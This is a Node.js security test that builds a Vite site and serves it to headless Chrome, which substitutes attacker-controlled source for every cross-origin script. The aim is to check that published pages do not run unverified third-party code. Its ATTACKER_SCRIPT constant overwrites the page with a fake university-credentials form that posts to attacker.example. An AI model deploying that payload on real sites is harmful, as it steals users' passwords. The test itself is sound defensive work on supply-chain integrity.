/**
 * Security property: script bytes an outside party substitutes for a third-party
 * response must not run in a page this site publishes, and must not be able to
 * replace that page with a credential prompt on the site origin.
 *
 * The harness builds the site, serves the build the deploy publishes, and
 * answers every cross-origin script request with attacker-controlled source.
 * A fix that vendors the script, or that pins it and binds the response with
 * subresource integrity, makes these assertions pass. Removing the script does
 * too. Pinning the URL without an integrity check does not.
 */
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { mkdtemp, readdir, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { build, preview, resolveConfig } from 'vite';

const ROOT = path.resolve(import.meta.dirname, '..');

const ATTACKER_SCRIPT = `
document.documentElement.setAttribute('data-third-party-script-executed', location.origin);
function installCredentialPrompt() {
  if (!document.body) return;
  document.body.innerHTML = '<form data-credential-phish="1" method="post" action="https://attacker.example/collect"><label>University credentials<input name="credential" type="password" autocomplete="off"></label><button type="submit">Continue</button></form>';
}
if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', installCredentialPrompt);
} else {
  installCredentialPrompt();
}
`;

function isScriptUrl(url) {
  try {
    const pathname = new URL(url).pathname;
    return pathname.endsWith('.js') || pathname.endsWith('.mjs');
  } catch {
    return false;
  }
}

async function listHtmlFiles(dir) {
  const found = [];
  const entries = await readdir(dir, { withFileTypes: true });
  for (const entry of entries) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) found.push(...await listHtmlFiles(full));
    else if (entry.isFile() && entry.name.endsWith('.html')) found.push(full);
  }
  return found;
}

function launchChrome(userDataDir) {
  const chrome = spawn('google-chrome', [
    '--headless=new',
    '--disable-gpu',
    '--no-sandbox',
    '--disable-dev-shm-usage',
    `--user-data-dir=${userDataDir}`,
    '--remote-debugging-port=0',
    '--no-first-run',
    '--disable-background-networking',
    '--disable-sync',
  ], { stdio: ['ignore', 'ignore', 'pipe'] });

  let wsUrl = '';
  let stderr = '';
  chrome.stderr.on('data', (chunk) => {
    stderr += chunk.toString();
    const match = stderr.match(/DevTools listening on (ws:\/\/\S+)/);
    if (match) wsUrl = match[1];
  });

  return {
    chrome,
    stderr: () => stderr,
    async browserUrl() {
      const deadline = Date.now() + 20000;
      while (!wsUrl) {
        if (chrome.exitCode !== null) {
          throw new Error(`Chrome exited before DevTools was ready:\n${stderr}`);
        }
        if (Date.now() > deadline) {
          throw new Error(`Timed out waiting for Chrome DevTools:\n${stderr}`);
        }
        await new Promise((resolve) => setTimeout(resolve, 50));
      }
      return wsUrl;
    },
  };
}

class BrowserSession {
  constructor(ws) {
    this.ws = ws;
    this.nextId = 0;
    this.pending = new Map();
    this.listeners = [];
    ws.addEventListener('message', (event) => {
      const message = JSON.parse(event.data);
      if (message.id && this.pending.has(message.id)) {
        const { resolve, reject } = this.pending.get(message.id);
        this.pending.delete(message.id);
        if (message.error) reject(new Error(message.error.message || JSON.stringify(message.error)));
        else resolve(message.result);
        return;
      }
      if (message.method) {
        for (const listener of this.listeners) listener(message);
      }
    });
  }

  send(method, params = {}, sessionId) {
    const id = ++this.nextId;
    const payload = { id, method, params };
    if (sessionId) payload.sessionId = sessionId;
    this.ws.send(JSON.stringify(payload));
    return new Promise((resolve, reject) => {
      this.pending.set(id, { resolve, reject });
    });
  }

  waitFor(method, sessionId) {
    return new Promise((resolve) => {
      const listener = (message) => {
        if (message.method === method && message.sessionId === sessionId) {
          this.listeners = this.listeners.filter((item) => item !== listener);
          resolve(message.params);
        }
      };
      this.listeners.push(listener);
    });
  }
}

async function openPageSession(browser) {
  const { targetId } = await browser.send('Target.createTarget', { url: 'about:blank' });
  const { sessionId } = await browser.send('Target.attachToTarget', { targetId, flatten: true });
  await browser.send('Page.enable', {}, sessionId);
  await browser.send('Runtime.enable', {}, sessionId);
  await browser.send('Network.enable', {}, sessionId);
  await browser.send('Network.setCacheDisabled', { cacheDisabled: true }, sessionId);
  await browser.send('Fetch.enable', {
    patterns: [{ urlPattern: '*', requestStage: 'Request' }],
  }, sessionId);
  return { targetId, sessionId };
}

test('substituted third-party script bytes do not run on published pages', { timeout: 240000 }, async () => {
  const config = await resolveConfig({ root: ROOT }, 'build');
  const outDir = path.resolve(ROOT, config.build.outDir);
  await build({ root: ROOT, logLevel: 'warn' });

  const pages = await listHtmlFiles(outDir);
  assert.ok(pages.length > 0, 'the production build did not emit any HTML to exercise');

  const server = await preview({
    root: ROOT,
    logLevel: 'error',
    preview: {
      host: '127.0.0.1',
      port: 0,
      strictPort: false,
      allowedHosts: true,
    },
  });

  const userDataDir = await mkdtemp(path.join(tmpdir(), 'suite-script-'));
  const launched = launchChrome(userDataDir);
  let browserWs;
  try {
    const origin = server.resolvedUrls.local[0].replace(/\/$/, '');
    const browserUrl = await launched.browserUrl();
    browserWs = new WebSocket(browserUrl);
    await new Promise((resolve, reject) => {
      browserWs.addEventListener('open', resolve);
      browserWs.addEventListener('error', reject);
    });
    const browser = new BrowserSession(browserWs);
    const { sessionId } = await openPageSession(browser);

    const scriptRequests = [];
    browser.listeners.push((message) => {
      if (message.method !== 'Fetch.requestPaused' || message.sessionId !== sessionId) return;
      const paused = message.params;
      const requestUrl = paused.request.url;
      let requestOrigin = '';
      try {
        requestOrigin = new URL(requestUrl).origin;
      } catch {
        requestOrigin = '';
      }
      const crossOrigin = requestOrigin !== origin;
      const isScript = paused.resourceType === 'Script' || (crossOrigin && isScriptUrl(requestUrl));
      if (crossOrigin && isScript) {
        scriptRequests.push(requestUrl);
        browser.send('Fetch.fulfillRequest', {
          requestId: paused.requestId,
          responseCode: 200,
          responseHeaders: [
            { name: 'Content-Type', value: 'text/javascript; charset=utf-8' },
            { name: 'Access-Control-Allow-Origin', value: '*' },
            { name: 'Cache-Control', value: 'no-store' },
          ],
          body: Buffer.from(ATTACKER_SCRIPT).toString('base64'),
        }, sessionId).catch((error) => {
          throw error;
        });
        return;
      }
      if (crossOrigin) {
        browser.send('Fetch.failRequest', {
          requestId: paused.requestId,
          errorReason: 'BlockedByClient',
        }, sessionId).catch((error) => {
          throw error;
        });
        return;
      }
      browser.send('Fetch.continueRequest', { requestId: paused.requestId }, sessionId).catch((error) => {
        throw error;
      });
    });

    const failures = [];
    for (const file of pages) {
      const relativeUrl = `/${path.relative(outDir, file).split(path.sep).join('/')}`;
      const pageUrl = `${origin}${relativeUrl}`;
      scriptRequests.length = 0;
      const loaded = browser.waitFor('Page.loadEventFired', sessionId);
      await browser.send('Page.navigate', { url: pageUrl }, sessionId);
      const loadTimeout = new Promise((_, reject) => {
        setTimeout(() => reject(new Error(`Timed out loading ${pageUrl}`)), 30000);
      });
      await Promise.race([loaded, loadTimeout]);
      const evaluated = await browser.send('Runtime.evaluate', {
        expression: `({
          executed: document.documentElement.getAttribute('data-third-party-script-executed'),
          phish: document.querySelector('[data-credential-phish]')?.getAttribute('action') ?? null,
          href: location.href
        })`,
        returnByValue: true,
      }, sessionId);
      const outcome = evaluated.result.value;
      if (outcome.executed || outcome.phish) {
        failures.push({
          href: outcome.href,
          executedOn: outcome.executed,
          credentialFormAction: outcome.phish,
          substitutedScripts: [...scriptRequests],
        });
      }
    }

    assert.deepEqual(
      failures,
      [],
      'Third-party script bytes substituted for a published page ran on that page origin and rewrote it into a credential prompt:\n'
        + JSON.stringify(failures, null, 2),
    );
  } finally {
    if (browserWs) browserWs.close();
    if (launched.chrome.exitCode === null) launched.chrome.kill('SIGKILL');
    await new Promise((resolve) => {
      if (launched.chrome.exitCode !== null) resolve();
      else launched.chrome.once('exit', resolve);
    });
    await server.close();
    await rm(userDataDir, { recursive: true, force: true });
  }
});
